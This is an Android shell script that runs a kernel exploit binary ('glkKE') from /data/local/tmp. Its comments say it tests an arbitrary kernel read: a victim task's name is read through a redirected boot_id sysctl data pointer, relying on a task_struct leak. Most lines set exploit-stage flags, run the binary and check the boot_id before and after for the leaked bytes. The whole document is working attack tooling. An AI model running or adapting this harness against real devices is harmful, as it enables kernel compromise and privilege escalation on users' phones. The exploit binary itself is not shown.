#!/system/bin/sh
# Read the victim's task_struct->comm through boot_id's ctl_table.data.
# Expect the ASCII "ghostleaf_012345" as a UUID if both the read and the perf
# task_struct leak are sound.   $1 = tag
cd /data/local/tmp || exit 1
TAG=${1:-c1}
LOG=/data/local/tmp/ke_$TAG.log
B0=$(cat /proc/sys/kernel/random/boot_id)
env GLK_L5=1 GLK_L5_ORACLE=comm GLK_SHIFT=4 \
    GLK_CLEAN=1 GLK_OWNER_ZERO=1 GLK_RELEASE_PIPE=1 GLK_FAKE_TOP=1 \
    GLK_ONE_CALL=1 GLK_NO_FALLBACK=1 GLK_TASK_OWNER=1 GLK_ONE_SHOT=1 \
    GLK_DRIVE=1 GLK_ARM_CHILD=1 \
    timeout 400 ./glkKE --load-prebuilt-profile ./profile.bin > "$LOG" 2>&1
rc=$?
B1=$(cat /proc/sys/kernel/random/boot_id)
echo "tag=$TAG rc=$rc"
echo "  before=$B0"
echo "  after =$B1"
grep -E 'child_pid|oracle:|redirect' "$LOG" | tail -3
